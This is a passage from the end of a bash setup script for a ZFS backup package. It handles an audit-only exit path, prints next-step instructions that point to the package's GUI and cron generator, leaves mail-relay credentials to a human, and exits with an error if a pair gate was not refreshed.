# returning 0 on warnings, because there the warnings are advisory and the work
# has already been done.
if [ "$CHECK_ONLY" -eq 1 ]; then
    if [ "$PROBLEMS" -gt 0 ]; then
        audit_summary
        exit 1
    fi
    log "audit clean on $(hostname -s 2>/dev/null || hostname)"
    exit 0
fi
echo
log "===================================================================="
log "Automated part done. Next step:"
log "===================================================================="
# A3 (field 2026-11-05): this used to list four hand-written cron recipes
# ("Part 5, NOT scripted") from before gen-cron and the GUI existed. After the
# wizard had already done the work it read like unfinished business. The
# schedule is the package's job now; the one step that stays human is the mail relay.
cat <<'EOF'

  Relations, replicas and their schedule are made by the package itself:
      zfs-backup gui        (or: zfs-backup.sh --help)
  gen-cron.sh writes the cron lines. Do not write snapsend/delsnaps lines by hand.

  Mail: if direct delivery did not work (the notes above say so), a relay needs
  this host's SMTP credentials -- a decision for a human, not this script.

EOF

if [ "$GATE_REFRESH_FAILED" -eq 1 ]; then
    warn "the pair gate at $PAIR_GATE_PATH was NOT refreshed (Phase 7a above) -- this host still runs the old one. Exiting 1 so the self-update reports it."
    exit 1
fi
